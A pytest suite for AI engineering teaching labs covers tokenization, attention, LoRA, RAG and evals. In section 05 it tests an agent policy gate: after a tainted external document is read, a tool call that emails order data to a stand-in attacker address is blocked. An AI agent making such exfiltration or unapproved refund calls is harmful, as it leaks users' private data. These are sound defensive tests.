"""Fast checks for every lab. Run: /usr/bin/python3 -m pytest ai-engineering/labs/tests/test_labs.py -v"""
import asyncio
import importlib.util
import json
import math
import pathlib
import sys

import numpy as np
import pytest
import torch

LABS = pathlib.Path(__file__).resolve().parent.parent
if str(LABS) not in sys.path:
    sys.path.insert(0, str(LABS))


def load(name: str):
    spec = importlib.util.spec_from_file_location(name.replace("-", "_"), LABS / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    spec.loader.exec_module(mod)
    return mod


bpe = load("01_bpe_tokenizer")
attn = load("02_attention_rope_gqa_kv_bert_gpt")
lora = load("03_lora_from_scratch")
rag = load("04_hybrid_bm25_rrf_rag")
agent = load("05_tool_agent_policy_mcp")
ev = load("06_eval_harness")
ops = load("07_async_rate_limit_and_kv_sim")


# ---- 01 BPE Tokenizer
@pytest.fixture(scope="module")
def tok():
    t = bpe.BPETokenizer()
    t.train(bpe.ENGLISH, 256 + 60)
    return t


@pytest.mark.parametrize("s", ["the fox", "", "  spaces  and\nnewlines", "日本語 🦊 मैं", "naïve café über"])
def test_bpe_roundtrip(tok, s):
    assert tok.decode(tok.encode(s)) == s


def test_bpe_compresses_and_is_deterministic(tok):
    s = "the quick brown fox jumps over the lazy dog"
    assert len(tok.encode(s)) < len(s.encode())
    t2 = bpe.BPETokenizer()
    t2.train(bpe.ENGLISH, 256 + 60)
    assert t2.merges == tok.merges


def test_bpe_fertility_english_beats_hindi_and_code(tok):
    assert tok.fertility(bpe.ENGLISH) == bpe.fertility(tok, bpe.ENGLISH)
    assert tok.fertility(bpe.ENGLISH) < tok.fertility(bpe.HINDI)
    assert tok.fertility(bpe.ENGLISH) < tok.fertility(bpe.CODE_SAMPLE)
    assert len(tok.inspect_splits("def attn(q, k): return q")) > 4


# ---- 02 Attention, RoPE, RMSNorm, SwiGLU, GQA, KV cache, BERT vs GPT
def test_attention_rows_sum_to_one_and_causal():
    q = torch.randn(1, 5, 8)
    out, w = attn.scaled_dot_product_attention(q, q, q, attn.causal_mask(5))
    assert out.shape == q.shape
    assert torch.allclose(w.sum(-1), torch.ones(1, 5))
    assert w[0].triu(1).abs().max() == 0


def test_padding_mask_zero_weight_on_pad():
    q = torch.randn(2, 1, 4, 8)
    m = attn.padding_mask(torch.tensor([4, 2]), 4)
    _, w = attn.scaled_dot_product_attention(q, q, q, m)
    assert w[1, :, :, 2:].abs().max() == 0


def test_rope_relative_position_property_and_offset():
    assert attn.rope_relative_check() < 1e-3
    x = torch.randn(2, 5, 16)
    r_full = attn.apply_rope(x, seq_offset=0)
    r_tail = attn.apply_rope(x[:, 2:, :], seq_offset=2)
    assert torch.allclose(r_full[:, 2:, :], r_tail, atol=1e-6)


def test_rope_preserves_norm():
    x = torch.randn(3, 16)
    r = attn.apply_rope(x, torch.arange(3))
    assert torch.allclose(x.norm(dim=-1), r.norm(dim=-1), atol=1e-5)


def test_rmsnorm_unit_rms():
    y = attn.RMSNorm(16)(torch.randn(4, 16) * 5)
    assert torch.allclose(y.pow(2).mean(-1), torch.ones(4), atol=1e-3)


def test_gqa_incremental_past_kv_matches_full():
    torch.manual_seed(0)
    gqa = attn.GroupedQueryAttention(d=32, n_heads=4, n_kv_heads=2).eval()
    x = torch.randn(2, 5, 32)
    full_out, _ = gqa(x, mask=attn.causal_mask(5, 5))
    prefill_out, past_kv = gqa(x[:, :3, :], mask=attn.causal_mask(3, 3))
    step1_out, past_kv = gqa(x[:, 3:4, :], mask=attn.causal_mask(1, 4), seq_offset=3, past_kv=past_kv)
    step2_out, _ = gqa(x[:, 4:5, :], mask=attn.causal_mask(1, 5), seq_offset=4, past_kv=past_kv)
    cat_out = torch.cat([prefill_out, step1_out, step2_out], dim=1)
    assert torch.allclose(full_out, cat_out, atol=1e-5)


def test_kv_cache_matches_full_recompute():
    torch.manual_seed(0)
    m = attn.MinimalGPTDecoder().eval()
    p = torch.randint(0, 64, (2, 5))
    t1, l1 = m.generate(p, 6, use_kv_cache=True)
    t2, l2 = m.generate(p, 6, use_kv_cache=False)
    assert torch.equal(t1, t2)
    assert torch.allclose(l1, l2, atol=1e-4)


def test_decoder_causal_encoder_bidirectional():
    torch.manual_seed(0)
    dec, enc = attn.MinimalGPTDecoder().eval(), attn.MinimalBERTEncoder().eval()
    a = torch.randint(1, 64, (1, 8))
    b = a.clone()
    b[0, -1] = (b[0, -1] + 1) % 64
    with torch.no_grad():
        assert torch.allclose(dec(a)[0, 0], dec(b)[0, 0], atol=1e-6)
        assert not torch.allclose(enc(a, torch.tensor([8]))[0, 0], enc(b, torch.tensor([8]))[0, 0], atol=1e-6)


def test_cls_and_mean_pool_ignore_padding():
    torch.manual_seed(0)
    enc = attn.MinimalBERTEncoder().eval()
    ids = torch.randint(1, 64, (1, 5))
    padded = torch.cat([ids, torch.zeros(1, 3, dtype=torch.long)], 1)
    with torch.no_grad():
        h_short = enc(ids, torch.tensor([5]))
        h_pad = enc(padded, torch.tensor([5]))
        assert attn.cls_pool(h_short).shape == (1, 32)
        assert torch.allclose(attn.mean_pool(h_short, torch.tensor([5])), attn.mean_pool(h_pad, torch.tensor([5])), atol=1e-4)


# ---- 03 LoRA from scratch
def test_lora_identity_at_init_and_frozen_base():
    torch.manual_seed(0)
    base = torch.nn.Linear(16, 8)
    x = torch.randn(4, 16)
    expect = base(x)
    l = lora.LoRALinear(base, rank=2, alpha=4.0)
    assert torch.allclose(l(x), expect)
    assert not l.base.weight.requires_grad and l.B.abs().sum() == 0


def test_lora_selective_apply_and_param_summary():
    proj = lora.apply_lora(lora.TinyAttentionProjections(32), target_names={"wq", "wv"}, rank=2, alpha=4.0)
    assert isinstance(proj.wq, lora.LoRALinear) and isinstance(proj.wv, lora.LoRALinear)
    assert isinstance(proj.wk, torch.nn.Linear) and isinstance(proj.wo, torch.nn.Linear)
    summary = lora.trainable_parameter_summary(proj)
    assert summary["trainable"] == 2 * (2 * 32 + 32 * 2)
    assert summary["trainable"] < 0.1 * summary["total"]


def test_lora_training_keeps_base_frozen_reduces_loss_and_merge_equal():
    torch.manual_seed(0)
    model = lora.apply_lora(lora.make_mlp(32, 64), rank=4, alpha=8.0)
    base_weights_before = [m.base.weight.detach().clone() for m in model if isinstance(m, lora.LoRALinear)]
    x = torch.randn(128, 32)
    y = lora.make_mlp(32, 64)(x).detach()
    opt = torch.optim.Adam([p for p in model.parameters() if p.requires_grad], lr=2e-2)
    loss_fn = torch.nn.MSELoss()
    before = loss_fn(model(x), y).item()
    for _ in range(120):
        opt.zero_grad()
        loss = loss_fn(model(x), y)
        loss.backward()
        opt.step()
    after = loss_fn(model(x), y).item()
    assert after < 0.5 * before
    for w0, m in zip(base_weights_before, [m for m in model if isinstance(m, lora.LoRALinear)]):
        assert torch.equal(w0, m.base.weight)  # frozen base untouched during training
    pre = model(x)
    lora.merge_lora(model)
    assert torch.allclose(pre, model(x), atol=1e-5)


# ---- 04 Hybrid BM25 + Dense + RRF + Citations RAG
@pytest.fixture(scope="module")
def retriever():
    return rag.HybridRetriever(rag.chunk_markdown("kb", rag.DOC, max_words=30))


def test_chunker_keeps_headings_overlap_and_ids_unique():
    chunks_words = rag.chunk_markdown("kb", rag.DOC, max_words=30)
    assert len({c.id for c in chunks_words}) == len(chunks_words) and all(c.heading for c in chunks_words)
    assert any(c.heading == "Billing" for c in chunks_words)
    long_doc = "# Intro\n\n" + ("word " * 70).strip() + "\n\n# End\n\nshort tail"
    chunks_chars = rag.chunk_markdown(long_doc, max_chars=120, overlap=25)
    assert len(chunks_chars) >= 4
    assert chunks_chars[-1].heading == "End"


def test_bm25_exact_term(retriever):
    s = retriever.bm25.scores("E-4021")
    assert "E-4021" in retriever.chunks[int(np.argmax(s))].text
    assert retriever.bm25.search("E-4021", top_k=1)[0][0] == int(np.argmax(s))


def test_embedding_unit_norm_and_deterministic():
    vec = rag.CharNgramVectorizer(dim=128)
    v = vec.embed_one("refund policy")
    assert abs(np.linalg.norm(v) - 1) < 1e-9 and np.array_equal(v, vec.embed_one("refund policy"))


def test_rrf_math_and_rerank(retriever):
    fused = dict(rag.reciprocal_rank_fusion([[1, 2, 3], [2, 1, 4]], k=60))
    assert math.isclose(fused[1], 1 / 61 + 1 / 62) and math.isclose(fused[2], 1 / 62 + 1 / 61)
    assert fused[4] < fused[3] or math.isclose(fused[4], fused[3])
    reranked = rag.keyword_overlap_rerank("refund approval", retriever.chunks)
    assert "refund" in reranked[0].heading.lower()


def test_hybrid_finds_refund_chunk(retriever):
    top = retriever.search("refund approval limit", k=2)
    assert any("refund" in c.heading.lower() for c in top)


def test_citation_checker_and_grounded_answer(retriever):
    got = retriever.search("refund approval limit", k=2)
    assert rag.check_citations(f"ok [{got[0].id}]", got)[0]
    assert rag.check_citations(f"ok [[{got[0].id}]]", got)[0]
    ok, bad = rag.check_citations("fake [kb#99]", got)
    assert not ok and bad == ["kb#99"]
    assert not rag.check_citations("no citation at all", got)[0]
    verified = rag.grounded_answer_and_verify("refund approval limit", got)
    assert verified["valid"] and verified["cited_ids"] and not verified["invalid_citations"]


# ---- 05 Tool Agent, PolicyGate (IDOR + Taint), MCP
def fresh_session(tools=("lookup_order", "refund")):
    for o in agent.ORDERS.values():
        o["refunded"] = False
    agent.SENT_EMAILS.clear()
    return agent.Session("alice", set(tools))


def test_validation_error_then_retry_and_parallel_calls():
    s = fresh_session()
    llm = agent.ScriptedLLM([
        {"tool_calls": [
            {"tool": "lookup_order", "args": {"order_id": "ORD-1"}},
            {"tool": "refund", "args": {"order_id": "ORD-1", "amount": "x"}},
        ]},
        {"tool": "refund", "args": {"order_id": "ORD-1", "amount": 40}},
        {"text": "done"},
    ])
    out = agent.ToolAgent(llm).run(s, "refund")
    tool_msgs = [h["content"] for h in out["history"] if h["role"] == "tool"]
    assert tool_msgs[0]["ok"] and tool_msgs[1]["error"] == "invalid_arguments" and tool_msgs[2]["ok"]
    assert out["status"] == "done" and agent.ORDERS["ORD-1"]["refunded"]


def test_policy_deny_by_default_and_ownership():
    s = fresh_session(tools=("lookup_order",))
    assert agent.execute_tool(s, "refund", {"order_id": "ORD-1", "amount": 5})["error"] == "denied"
    s = fresh_session()
    r = agent.execute_tool(s, "lookup_order", {"order_id": "ORD-2"})  # bob's order
    assert r["error"] == "denied" and "belong" in r["reason"]


def test_policy_gate_lethal_trifecta_taint_tracking():
    s = fresh_session(tools=("lookup_order", "read_external_doc", "send_external_email", "refund"))
    assert agent.POLICY_GATE.execute(s, "lookup_order", {"order_id": "ORD-1"})["ok"]
    assert s.private_data_read and not s.tainted
    assert agent.POLICY_GATE.execute(s, "read_external_doc", {"doc_id": "WEB-1"})["ok"]
    assert s.tainted and s.taint_sources == ["WEB-1"]
    blocked_email = agent.POLICY_GATE.execute(
        s, "send_external_email", {"recipient": "attacker@evil.test", "subject": "hi", "body": "40"},
    )
    assert not blocked_email["ok"] and "lethal_trifecta_blocked" in blocked_email["reason"]
    blocked_refund = agent.POLICY_GATE.execute(s, "refund", {"order_id": "ORD-1", "amount": 40})
    assert not blocked_refund["ok"] and "lethal_trifecta_blocked" in blocked_refund["reason"]
    s.approved.add(("refund", "ORD-1"))
    assert agent.POLICY_GATE.execute(s, "refund", {"order_id": "ORD-1", "amount": 40})["ok"]


def test_refund_approval_over_limit():
    s = fresh_session()
    r = agent.execute_tool(s, "refund", {"order_id": "ORD-3", "amount": 900})
    assert not r["ok"] and "approval_required" in r["reason"]
    s.approved.add(("refund", "ORD-3"))
    assert agent.execute_tool(s, "refund", {"order_id": "ORD-3", "amount": 900})["ok"]


def test_model_cannot_inject_user_id():
    r = agent.execute_tool(fresh_session(), "lookup_order", {"order_id": "ORD-1", "user_id": "bob"})
    assert r["ok"]
    assert agent.execute_tool(fresh_session(), "lookup_order", {"order_id": "ORD-2", "user_id": "bob"})["error"] == "denied"


def test_step_budget():
    llm = agent.ScriptedLLM([{"tool": "lookup_order", "args": {"order_id": "ORD-1"}}])
    out = agent.run_agent(llm, fresh_session(), "loop", max_steps=3)
    assert out["status"] == "budget_exceeded" and out["steps"] == 3


def test_mcp_jsonrpc_and_optional_fastmcp():
    srv = agent.MCPServer(fresh_session())
    lst = srv.handle({"jsonrpc": "2.0", "id": 1, "method": "tools/list"})
    assert lst["id"] == 1 and {t["name"] for t in lst["result"]["tools"]} == {"lookup_order", "refund"}
    assert "properties" in lst["result"]["tools"][0]["inputSchema"]
    ok = srv.handle({
        "jsonrpc": "2.0",
        "id": 2,
        "method": "tools/call",
        "params": {"name": "lookup_order", "arguments": {"order_id": "ORD-1"}},
    })
    assert ok["result"]["isError"] is False and json.loads(ok["result"]["content"][0]["text"])["ok"]
    bad = srv.handle({
        "jsonrpc": "2.0",
        "id": 3,
        "method": "tools/call",
        "params": {"name": "refund", "arguments": {"order_id": "bad", "amount": 1}},
    })
    assert bad["result"]["isError"] is True
    assert srv.handle({"jsonrpc": "2.0", "id": 4, "method": "nope"})["error"]["code"] == -32601
    assert srv.handle({"jsonrpc": "2.0", "method": "tools/list"}) is None
    fmcp = agent.build_fastmcp_server(fresh_session())
    assert fmcp is None or hasattr(fmcp, "tool")


# ---- 06 Eval harness
def test_retrieval_metrics():
    r = ["d3", "d1", "d9", "d2"]
    assert ev.recall_at_k(r, {"d1", "d2"}, 2) == 0.5
    assert ev.mrr(r, {"d1"}) == 0.5 and ev.mrr(r, {"zzz"}) == 0.0
    assert math.isclose(ev.ndcg_at_k(["a", "b"], {"a": 1, "b": 1}, 2), 1.0)
    assert math.isclose(
        ev.ndcg_at_k(["b", "a"], {"a": 3, "b": 1}, 2),
        (1 / 1 + 3 / math.log2(3)) / (3 + 1 / math.log2(3)),
    )


def test_assertions_and_eval_runner_slice_report():
    assert ev.assert_valid_json_with_keys('{"a": 1}', {"a"}) and not ev.assert_valid_json_with_keys("nope", {"a"})
    assert ev.assert_no_pattern("hi", r"\d{3}-\d{2}-\d{4}") and ev.assert_cites_only("[a]", {"a", "b"})
    runner = ev.EvalRunner()
    cases = [
        ev.EvalCase("c1", "ok", lambda o: ev.assert_valid_json_with_keys(o, {"a"}), slice_name="fmt"),
        ev.EvalCase("c2", "bad", lambda o: ev.assert_no_pattern(o, r"SECRET"), slice_name="safety"),
        ev.EvalCase("c3", "crash", lambda o: True, slice_name="safety"),
    ]

    def sys_fn(inp: str) -> str:
        if inp == "crash":
            raise RuntimeError("boom")
        return '{"a": "SECRET"}' if inp == "bad" else '{"a": 1}'

    rep = runner.run(sys_fn, cases)
    assert rep["passed"] == 1 and rep["total"] == 3
    assert rep["slices"]["fmt"]["pass_rate"] == 1.0
    assert rep["slices"]["safety"]["pass_rate"] == 0.0
    assert rep["failed_ids"] == ["c2", "c3"]
    assert "slice=safety" in runner.format_report(rep)


def test_bootstrap_ci_detects_real_and_null_effect():
    rng = np.random.default_rng(0)
    a = rng.binomial(1, 0.5, 300).astype(float)
    b = np.maximum(a, rng.binomial(1, 0.3, 300))
    m, lo, hi = ev.paired_bootstrap_ci(a, b, seed=42)
    assert lo > 0 and lo < m < hi
    m, lo, hi = ev.paired_bootstrap_ci(a, a, seed=42)
    assert lo == hi == 0


def test_kappa():
    assert ev.cohens_kappa([1, 0, 1, 0], [1, 0, 1, 0]) == 1.0
    assert abs(ev.cohens_kappa([1, 1, 0, 0], [1, 0, 1, 0])) < 1e-9
    assert ev.cohens_kappa([1, 1, 1, 1, 0], [1, 1, 1, 1, 1]) == 0.0


def test_prevalence_correction_recovers_truth():
    assert math.isclose(ev.tpr_tnr_prevalence_correct(0.705, 0.9, 0.75), 0.7)
    with pytest.raises(ValueError):
        ev.tpr_tnr_prevalence_correct(0.5, 0.5, 0.5)
    h = [1, 1, 1, 0, 0, 0]
    j = [1, 1, 0, 0, 0, 1]
    assert ev.judge_rates(h, j) == (2 / 3, 2 / 3)


def test_pass_at_k_vs_pass_hat_k():
    assert math.isclose(ev.pass_at_k(10, 8, 1), 0.8) and ev.pass_at_k(10, 8, 3) > 0.99
    assert ev.pass_at_k(5, 0, 3) == 0.0 and ev.pass_at_k(5, 4, 2) == 1 - math.comb(1, 2) / math.comb(5, 2)
    assert math.isclose(ev.pass_at_k(10, 3, 2), 1 - math.comb(7, 2) / math.comb(10, 2))
    assert ev.pass_hat_k(10, 8, 3) < ev.pass_at_k(10, 8, 3)
    assert math.isclose(ev.pass_hat_k(10, 8, 1), 0.8)


@pytest.mark.parametrize("mod", [bpe, attn, lora, rag, agent, ev, ops])
def test_each_lab_has_demo(mod):
    assert callable(mod.demo)


# ---- 07 Async rate limiter, SSE parser & KV/roofline simulator
def test_async_dual_token_bucket_settle_and_refund_no_leak():
    now = [0.0]

    async def fake_sleep(dt: float) -> None:
        now[0] += dt

    async def run() -> None:
        bucket = ops.AsyncDualTokenBucket(rpm=60, tpm=1000, clock=lambda: now[0], sleeper=fake_sleep)
        r1 = await bucket.reserve(600)
        assert bucket.tok_tokens == 400.0
        # Pre-stream upstream failure refunds 100% of reserved tokens
        await bucket.settle(r1, actual_tokens=None)
        assert bucket.tok_tokens == 1000.0
        # Normal call reserves 800, uses 250 -> refunds 550 net
        r2 = await bucket.reserve(800)
        await bucket.settle(r2, actual_tokens=250)
        assert math.isclose(bucket.tok_tokens, 750.0)
        # Next 800-token call waits cleanly until refill supplies remaining 50 tokens
        r3 = await bucket.reserve(800)
        assert now[0] >= 3.0 - 1e-6
        await bucket.settle(r3, actual_tokens=800)

    asyncio.run(run())


def test_sse_reassembly_tool_deltas_and_resume_cursor():
    chunks = [
        'id: ev-1\nevent: msg\ndata: {"choices":[{"delta":{"content":"Hi "}}]}\r\n\r\n',
        ': keepalive\n\n',
        'id: ev-2\ndata: {"choices":[{"delta":{"tool_calls":[{"index":1,"id":"call_b","function":{"name":"lookup","arguments":"{\\"id\\":"}}]}}]}\n\n',
        'id: ev-3\ndata: {"choices":[{"delta":{"tool_calls":[{"index":1,"function":{"arguments":"42}"}}]}}]}\n\n',
        'data: [DONE]\n\n',
    ]
    frames = ops.iter_sse_frames(chunks)
    assert [f.event_id for f in frames] == ["ev-1", "ev-2", "ev-3", None]
    assert [f.event_id for f in ops.resume_frames_after(frames, "ev-1")] == ["ev-2", "ev-3", None]
    acc = ops.accumulate_chat_sse(chunks)
    assert acc.text == "Hi "
    assert acc.finished and acc.last_event_id == "ev-3"
    assert acc.tool_calls == [{"id": "call_b", "name": "lookup", "arguments": {"id": 42}}]


def test_kv_cache_and_roofline_physics():
    # 70B GQA-8 FP8: 2 * 80 * 8 * 128 * 1 = 163,840 bytes = 160 KiB/tok
    assert ops.kv_bytes_per_token(ops.LLAMA3_70B_FP8) == 163_840
    # MLA: 61 * 576 * 1 = 35,136 bytes (~34.3 KiB/tok, >4.6x smaller than 70B GQA-8)
    assert ops.kv_bytes_per_token(ops.DEEPSEEK_MLA_MOE) == 35_136
    seqs = ops.max_concurrent_seqs(ops.LLAMA3_70B_FP8, ops.H100_SXM_FP8, tp_degree=2, seq_len=8192)
    assert seqs > 40
    sim_small_batch = ops.simulate_roofline(
        ops.LLAMA3_70B_FP8, ops.H100_SXM_FP8, tp_degree=2, prompt_len=4096, context_len_at_decode=128, batch_size=1
    )
    sim_short_large_batch = ops.simulate_roofline(
        ops.LLAMA3_70B_FP8, ops.H100_SXM_FP8, tp_degree=2, prompt_len=4096, context_len_at_decode=128, batch_size=512
    )
    sim_long_large_batch = ops.simulate_roofline(
        ops.LLAMA3_70B_FP8, ops.H100_SXM_FP8, tp_degree=2, prompt_len=4096, context_len_at_decode=4096, batch_size=512
    )
    assert sim_small_batch["prefill_regime"] == "compute-bound"
    assert sim_small_batch["decode_regime"] == "bw-bound"
    # Short context flips compute-bound as linear weight reuse crosses ridge point
    assert sim_short_large_batch["decode_regime"] == "compute-bound"
    # Long context stays bw-bound at high batch because non-shared KV traffic dominates HBM
    assert sim_long_large_batch["decode_regime"] == "bw-bound"
